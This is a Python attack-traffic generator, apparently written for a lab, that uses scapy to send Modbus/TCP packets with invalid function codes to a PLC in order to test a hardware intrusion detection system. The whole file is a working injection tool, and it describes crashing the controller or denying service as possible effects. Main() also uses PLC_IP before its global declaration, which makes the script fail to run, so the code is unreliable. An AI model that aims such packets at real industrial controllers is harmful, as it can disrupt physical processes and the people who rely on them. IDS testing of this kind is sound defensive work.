#!/usr/bin/env python3
"""
============================================================================
Function Code Injection Attack Generator
============================================================================
Purpose: Generate Modbus/TCP packets with INVALID function codes
         to test IDS function code injection detection
Author: Noe S Setenta Jr
Usage: python fc_inject.py
============================================================================
"""

from scapy.all import *
import struct
import time
import argparse

# Configuration
PLC_IP = "192.168.1.10"
PLC_PORT = 502
SOURCE_IP = "192.168.1.100"
SOURCE_PORT = 50000

# Invalid function codes (not in Modbus spec or not in whitelist)
INVALID_FUNCTION_CODES = [
    0x99,  # Completely invalid
    0xAB,  # Completely invalid
    0xFF,  # Completely invalid
    0x20,  # Reserved/unused
    0x7F,  # Exception indicator
    0x90,  # User-defined (not in standard whitelist)
]

def create_fc_injection_packet(transaction_id, invalid_fc):
    """
    Create Modbus/TCP packet with INVALID function code
    
    This simulates an attacker trying to:
    - Execute undefined operations
    - Exploit undocumented function codes
    - Cause PLC malfunction
    """
    
    # Build layers
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src="11:22:33:44:55:66")
    ip = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    
    # MBAP Header
    mbap_header = struct.pack('>HHHB',
                              transaction_id,
                              0,      # Protocol ID
                              6,      # Length
                              0x01)   # Unit ID
    
    # PDU with INVALID function code
    pdu = struct.pack('>BHH',
                      invalid_fc,  # INVALID FUNCTION CODE!
                      0x0000,      # Address (doesn't matter)
                      0x0001)      # Quantity (doesn't matter)
    
    modbus_payload = mbap_header + pdu
    packet = eth / ip / tcp / Raw(load=modbus_payload)
    
    return packet


def send_fc_injection_attack(trans_id, fc_list=None):
    """
    Send function code injection attacks
    
    Args:
        trans_id: Starting transaction ID
        fc_list: List of invalid FCs to try (default: all)
    """
    if fc_list is None:
        fc_list = INVALID_FUNCTION_CODES
    
    print("\n" + "="*70)
    print("FUNCTION CODE INJECTION ATTACK")
    print("="*70)
    print(f"Target: {PLC_IP}:{PLC_PORT}")
    print(f"Attack type: Invalid Function Code Injection")
    print(f"Function codes to test: {[hex(fc) for fc in fc_list]}")
    print("="*70 + "\n")
    
    for i, invalid_fc in enumerate(fc_list):
        print(f"[ATTACK {i+1}/{len(fc_list)}] Injecting FC={hex(invalid_fc)}")
        print(f"    Transaction ID: {trans_id + i}")
        print(f"    Expected result: IDS should ALERT (FC Injection)")
        
        packet = create_fc_injection_packet(trans_id + i, invalid_fc)
        sendp(packet, verbose=False)
        
        print(f"    ✓ Packet sent")
        time.sleep(0.5)
    
    print("\n" + "="*70)
    print(f"✓ Sent {len(fc_list)} function code injection attacks")
    print("  Check LEDR[2] on DE1-SoC - should light up!")
    print("  Check SignalTap - counter_fc_alert should increment")
    print("="*70)


def send_mixed_fc_attacks(num_attacks=10):
    """
    Send multiple FC injection attacks with different invalid codes
    """
    print("\n" + "="*70)
    print("MIXED FUNCTION CODE INJECTION ATTACKS")
    print("="*70)
    
    trans_id = 1000
    
    for i in range(num_attacks):
        # Cycle through invalid FCs
        invalid_fc = INVALID_FUNCTION_CODES[i % len(INVALID_FUNCTION_CODES)]
        
        print(f"\n[ATTACK {i+1}/{num_attacks}]")
        print(f"  FC: {hex(invalid_fc)}")
        
        packet = create_fc_injection_packet(trans_id + i, invalid_fc)
        sendp(packet, verbose=False)
        
        print(f"  ✓ Sent")
        time.sleep(0.5)
    
    print("\n" + "="*70)
    print(f"✓ Attack sequence complete: {num_attacks} packets")
    print("="*70)


def demonstrate_fc_injection():
    """
    Educational demonstration of FC injection attack
    """
    print("\n" + "="*70)
    print("DEMONSTRATION: Function Code Injection Attack")
    print("="*70)
    print("""
This attack exploits Modbus/TCP's lack of authentication by sending
packets with INVALID or UNAUTHORIZED function codes.

ATTACK SCENARIO:
An attacker sends FC=0x99 (which doesn't exist in Modbus spec)

POTENTIAL IMPACT:
1. Cause PLC to crash or enter error state
2. Execute undocumented/hidden functions
3. Bypass access controls (if vendor added secret FCs)
4. Cause denial of service

DEFENSE (Your IDS):
- Whitelist of authorized function codes (01-10, 0F, 10)
- Any FC not in whitelist → ALERT
- Hardware-accelerated detection < 10 µs

DEMONSTRATION:
""")
    
    input("Press Enter to send FC=0x99 attack packet...")
    
    print("\n[*] Crafting malicious packet:")
    print("    Function Code: 0x99 (INVALID - not in Modbus spec)")
    print("    Address: 0x0000")
    print("    Unit ID: 0x01")
    
    packet = create_fc_injection_packet(9999, 0x99)
    
    print("\n[*] Sending attack packet...")
    sendp(packet, verbose=False)
    
    print("\n[*] Packet sent!")
    print("\n✓ EXPECTED IDS BEHAVIOR:")
    print("  1. Parser extracts FC=0x99")
    print("  2. FSM checks against whitelist")
    print("  3. FC=0x99 NOT in whitelist → INVALID")
    print("  4. FSM transitions to LOG_ALERT state")
    print("  5. alert_type = 01 (FC Injection)")
    print("  6. alert_valid pulses HIGH")
    print("  7. LEDR[2] lights up (FC injection indicator)")
    print("  8. counter_fc_alert increments")
    print("\n✓ Attack detected in ~1.32 µs (hardware speed!)")
    print("="*70)


def main():
    parser = argparse.ArgumentParser(
        description='Generate Function Code Injection attacks',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python fc_inject.py                    # Send all invalid FCs
  python fc_inject.py -n 20              # Send 20 mixed attacks
  python fc_inject.py --demo             # Educational demo
  python fc_inject.py --fc 0x99 0xAB     # Specific FCs only
        """
    )
    
    parser.add_argument('-n', '--num-attacks', type=int, default=None,
                       help='Number of attacks to send')
    parser.add_argument('--fc', nargs='+', type=lambda x: int(x, 0),
                       help='Specific function codes to inject (hex)')
    parser.add_argument('--demo', action='store_true',
                       help='Run educational demonstration')
    parser.add_argument('--target-ip', type=str, default=PLC_IP,
                       help=f'Target IP (default: {PLC_IP})')
    
    args = parser.parse_args()
    
    global PLC_IP
    PLC_IP = args.target_ip
    
    if args.demo:
        demonstrate_fc_injection()
        return
    
    print("\n⚠️  IMPORTANT: Before running:")
    print("   1. Set SW[0] = 1 on DE1-SoC (ground_truth = attack)")
    print("   2. Start SignalTap capture in Quartus")
    print("   3. Watch LEDR[2] - should light up on detection")
    print("   4. Press Enter to begin attack...")
    input()
    
    try:
        if args.num_attacks:
            send_mixed_fc_attacks(args.num_attacks)
        elif args.fc:
            send_fc_injection_attack(1, args.fc)
        else:
            send_fc_injection_attack(1)
    except KeyboardInterrupt:
        print("\n\n[!] Interrupted by user")
    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    main()